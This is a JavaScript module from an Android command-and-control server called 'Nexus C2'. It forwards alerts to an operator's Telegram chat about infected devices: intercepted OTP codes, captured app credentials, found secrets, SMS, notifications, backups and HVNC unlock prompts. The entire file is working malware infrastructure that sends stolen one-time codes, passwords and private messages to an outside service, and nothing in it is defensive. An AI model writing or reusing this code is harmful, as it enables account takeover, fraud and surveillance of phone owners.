'use strict';
/**
 * core/telegram.js — Telegram Bot notifier for Nexus C2
 *
 * Config lives in the `settings` table under key 'telegram':
 *   {
 *     enabled:  false,
 *     token:    "123456:ABC...",          // @BotFather token
 *     chat_id:  "-1001234567890",         // operator chat / group / channel
 *     events:   { device_online, device_offline, otp, credential, secret,
 *                 unlock_request, backup, sms, notification, keylog, unlock_result },
 *     silent:   false,                    // disable_notification
 *     prefix:   "Nexus C2"                // message header prefix
 *   }
 *
 * Zero dependencies — uses Node's built-in https module.
 * Outgoing messages go through a serialized queue with retry/backoff so a
 * Telegram hiccup never blocks the websocket hub.
 */

const https = require('https');
const { run, get } = require('./db');

const SETTINGS_KEY = 'telegram';

const DEFAULT_EVENTS = {
  device_online:    true,
  device_offline:   false,
  otp:              true,
  credential:       true,
  secret:           true,
  unlock_request:   true,
  unlock_result:    true,
  backup:           true,
  sms:              false,
  notification:     false,
  keylog:           false,
  command:          false,
};

const DEFAULT_CONFIG = {
  enabled: false,
  token:   '',
  chat_id: '',
  events:  { ...DEFAULT_EVENTS },
  silent:  false,
  prefix:  'Nexus C2',
};

let _cache = null;
let _cacheAt = 0;
const CACHE_TTL = 5000;

// ── Config ────────────────────────────────────────────────────────────────────
async function getConfig() {
  if (_cache && Date.now() - _cacheAt < CACHE_TTL) return _cache;
  let cfg = { ...DEFAULT_CONFIG, events: { ...DEFAULT_EVENTS } };
  try {
    const row = await get(`SELECT value FROM settings WHERE key=?`, [SETTINGS_KEY]);
    if (row?.value) {
      const saved = JSON.parse(row.value);
      cfg = {
        ...cfg,
        ...saved,
        events: { ...DEFAULT_EVENTS, ...(saved.events || {}) },
      };
    }
  } catch (e) { console.error('[tg] config load:', e.message); }
  _cache = cfg;
  _cacheAt = Date.now();
  return cfg;
}

async function saveConfig(patch = {}) {
  const cur = await getConfig();
  const next = {
    ...cur,
    ...patch,
    events: { ...cur.events, ...(patch.events || {}) },
  };
  // Normalize
  next.enabled = !!next.enabled;
  next.silent  = !!next.silent;
  next.token   = String(next.token || '').trim();
  next.chat_id = String(next.chat_id || '').trim();
  next.prefix  = String(next.prefix || '').slice(0, 64);

  await run(
    `INSERT INTO settings(key,value,updated) VALUES(?,?,EXTRACT(EPOCH FROM NOW())::BIGINT)
     ON CONFLICT(key) DO UPDATE SET value=excluded.value, updated=excluded.updated`,
    [SETTINGS_KEY, JSON.stringify(next)]
  );
  _cache = next;
  _cacheAt = Date.now();
  return next;
}

// ── Helpers ───────────────────────────────────────────────────────────────────
const esc = s => String(s ?? '')
  .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

const fmtTs = (ts) => new Date((ts || Date.now()) * 1000)
  .toLocaleString('en-GB', { timeZone: 'UTC', hour12: false });

// ── Low-level Bot API call ────────────────────────────────────────────────────
function apiCall(token, method, payload, timeoutMs = 15000) {
  return new Promise((resolve, reject) => {
    if (!token) return reject(new Error('no token'));
    const body = JSON.stringify(payload || {});
    const req = https.request({
      hostname: 'api.telegram.org',
      path: `/bot${token}/${method}`,
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(body),
      },
      timeout: timeoutMs,
    }, res => {
      let data = '';
      res.on('data', c => { data += c; });
      res.on('end', () => {
        try {
          const j = JSON.parse(data || '{}');
          if (!j.ok) return reject(new Error(j.description || `HTTP ${res.statusCode}`));
          resolve(j.result);
        } catch (e) { reject(new Error(`bad response (${res.statusCode})`)); }
      });
    });
    req.on('timeout', () => req.destroy(new Error('timeout')));
    req.on('error', reject);
    req.end(body);
  });
}

// ── Serialized send queue with retry ──────────────────────────────────────────
const _queue = [];
let _workerRunning = false;

function enqueue(job) {
  _queue.push(job);
  if (!_workerRunning) runWorker();
}

async function runWorker() {
  _workerRunning = true;
  while (_queue.length) {
    const job = _queue.shift();
    try { await job(); } catch (e) { console.error('[tg] job:', e.message); }
    // Telegram rate limit: ~1 msg / 50ms is plenty for an operator feed
    await new Promise(r => setTimeout(r, 60));
  }
  _workerRunning = false;
}

async function logResult(kind, ok, err) {
  try {
    await run(`INSERT INTO tg_log(kind,ok,err) VALUES(?,?,?)`,
      [kind || '', ok ? 1 : 0, err ? String(err).slice(0, 500) : null]);
  } catch {}
}

/**
 * Send a raw text message (HTML). Retries 3× with backoff on transient errors.
 */
async function sendMessage(text, { kind = 'manual', silent = false } = {}) {
  const cfg = await getConfig();
  if (!cfg.token || !cfg.chat_id) {
    await logResult(kind, false, 'missing token/chat_id');
    return { ok: false, error: 'Telegram bot token or chat ID not configured' };
  }
  const payload = {
    chat_id: cfg.chat_id,
    text: String(text).slice(0, 4090),
    parse_mode: 'HTML',
    disable_web_page_preview: true,
    disable_notification: !!(silent || cfg.silent),
  };

  let lastErr = null;
  for (let attempt = 1; attempt <= 3; attempt++) {
    try {
      const result = await apiCall(cfg.token, 'sendMessage', payload);
      await logResult(kind, true, null);
      return { ok: true, message_id: result?.message_id };
    } catch (e) {
      lastErr = e;
      if (/unauthorized|chat not found|bad request/i.test(e.message)) break; // no point retrying
      await new Promise(r => setTimeout(r, 800 * attempt * attempt));
    }
  }
  await logResult(kind, false, lastErr?.message);
  return { ok: false, error: lastErr?.message || 'send failed' };
}

/**
 * Fire-and-forget event notifier. Cheap when disabled (config cache hit).
 */
function notify(kind, text, opts = {}) {
  const p = (async () => {
    const cfg = await getConfig();
    if (!cfg.enabled || !cfg.token || !cfg.chat_id) return;
    if (cfg.events && cfg.events[kind] === false) return;
    const header = cfg.prefix ? `<b>${esc(cfg.prefix)}</b>\n` : '';
    enqueue(() => sendMessage(header + text, { kind, silent: opts.silent }));
  })().catch(e => console.error('[tg] notify:', e.message));
  return p;
}

// ── High-level formatters (all return HTML strings) ───────────────────────────
const tgFmt = {
  deviceOnline(id, info = {}, name = '') {
    const i = info || {};
    return `🟢 <b>Device online</b>\n` +
      (name ? `Name: <b>${esc(name)}</b>\n` : '') +
      `ID: <code>${esc(id)}</code>\n` +
      (i.model  ? `Model: ${esc(i.brand || '')} ${esc(i.model)}\n` : '') +
      (i.android_version ? `Android: ${esc(i.android_version)}\n` : '') +
      (i.country ? `Country: ${esc(i.country)}\n` : '') +
      `⏰ ${fmtTs()}`;
  },

  deviceOffline(id, name = '') {
    return `🔴 <b>Device offline</b>\n` +
      (name ? `Name: <b>${esc(name)}</b>\n` : '') +
      `ID: <code>${esc(id)}</code>\n⏰ ${fmtTs()}`;
  },

  otp(id, name, otp, app, title, body) {
    return `🔑 <b>OTP intercepted</b>\n` +
      `Device: <b>${esc(name || id)}</b>\n` +
      `App: ${esc(app || '')}\n` +
      (title ? `Title: ${esc(title)}\n` : '') +
      `<b>Code: <code>${esc(otp)}</code></b>\n` +
      (body ? `<i>${esc(String(body).slice(0, 300))}</i>\n` : '') +
      `⏰ ${fmtTs()}`;
  },

  credential(id, name, c = {}) {
    return `🔐 <b>Credential captured</b>\n` +
      `Device: <b>${esc(name || id)}</b>\n` +
      `App: <b>${esc(c.app || c.pkg || '?')}</b>${c.pkg ? ` (<code>${esc(c.pkg)}</code>)` : ''}\n` +
      `Type: ${esc(c.kind || 'password')}\n` +
      (c.username ? `User: <code>${esc(c.username)}</code>\n` : '') +
      `Secret: <code>${esc(c.secret || '')}</code>\n` +
      (c.source ? `Source: ${esc(c.source)}\n` : '') +
      `⏰ ${fmtTs()}`;
  },

  secret(id, name, s = {}) {
    const val = String(s.value || '');
    const shown = val.length > 160 ? val.slice(0, 160) + '…' : val;
    return `💎 <b>Secret found</b> (${esc(s.kind || '?')})\n` +
      `Device: <b>${esc(name || id)}</b>\n` +
      (s.source ? `Source: ${esc(s.source)}\n` : '') +
      (s.context ? `Context: ${esc(String(s.context).slice(0, 200))}\n` : '') +
      `<code>${esc(shown)}</code>\n⏰ ${fmtTs()}`;
  },

  unlockRequest(id, name, pkg, app, kind) {
    return `🔓 <b>Password requested</b>\n` +
      `Device: <b>${esc(name || id)}</b>\n` +
      `App: <b>${esc(app || pkg || '?')}</b>${pkg ? ` (<code>${esc(pkg)}</code>)` : ''}\n` +
      `Needs: ${esc(kind || 'password')}\n` +
      `Open the panel → HVNC → 🔓 Unlock to answer.\n⏰ ${fmtTs()}`;
  },

  unlockResult(id, name, app, ok, detail) {
    return `${ok ? '✅' : '❌'} <b>Unlock ${ok ? 'success' : 'failed'}</b>\n` +
      `Device: <b>${esc(name || id)}</b>\n` +
      `App: <b>${esc(app || '?')}</b>\n` +
      (detail ? `${esc(String(detail).slice(0, 300))}\n` : '') +
      `⏰ ${fmtTs()}`;
  },

  backup(id, name, b = {}) {
    return `📦 <b>Full backup ready</b>\n` +
      `Device: <b>${esc(name || id)}</b>\n` +
      `File: ${esc(b.name || b.id || '')}\n` +
      `Size: ${esc(b.size_h || '')}\n` +
      `⏰ ${fmtTs()}`;
  },

  sms(id, name, from, body) {
    return `💬 <b>SMS</b> — ${esc(name || id)}\n` +
      `From: <code>${esc(from || '')}</code>\n${esc(String(body || '').slice(0, 500))}`;
  },

  notification(id, name, app, title, body) {
    return `🔔 <b>Notification</b> — ${esc(name || id)}\n` +
      `${esc(app || '')}: <b>${esc(title || '')}</b>\n${esc(String(body || '').slice(0, 300))}`;
  },
};

// ── Misc helpers ──────────────────────────────────────────────────────────────
async function sendTest() {
  return sendMessage(
    `✅ <b>Test notification</b>\nNexus C2 Telegram notifier is wired up.\n⏰ ${fmtTs()}`,
    { kind: 'test' }
  );
}

/** Read recent updates to auto-discover chat IDs (after user messages the bot). */
async function discoverChats() {
  const cfg = await getConfig();
  if (!cfg.token) return { ok: false, error: 'Bot token not configured' };
  try {
    const updates = await apiCall(cfg.token, 'getUpdates', { limit: 100, timeout: 0 }, 15000);
    const seen = new Map();
    for (const u of (updates || [])) {
      const m = u.message || u.channel_post || u.edited_message || u.my_chat_member;
      const chat = m?.chat;
      if (!chat) continue;
      const title = chat.title || [chat.first_name, chat.last_name].filter(Boolean).join(' ') || chat.username || String(chat.id);
      seen.set(String(chat.id), {
        id: String(chat.id),
        type: chat.type,
        title,
        username: chat.username || null,
        last: m.date || u.date || 0,
      });
    }
    const chats = [...seen.values()].sort((a, b) => b.last - a.last);
    return { ok: true, chats };
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

async function recentLog(limit = 30) {
  try {
    const { all } = require('./db');
    return await all(`SELECT * FROM tg_log ORDER BY id DESC LIMIT ?`, [Math.min(parseInt(limit) || 30, 200)]);
  } catch { return []; }
}

module.exports = {
  getConfig, saveConfig, sendMessage, notify, tgFmt, esc,
  sendTest, discoverChats, recentLog,
  DEFAULT_EVENTS, DEFAULT_CONFIG,
};
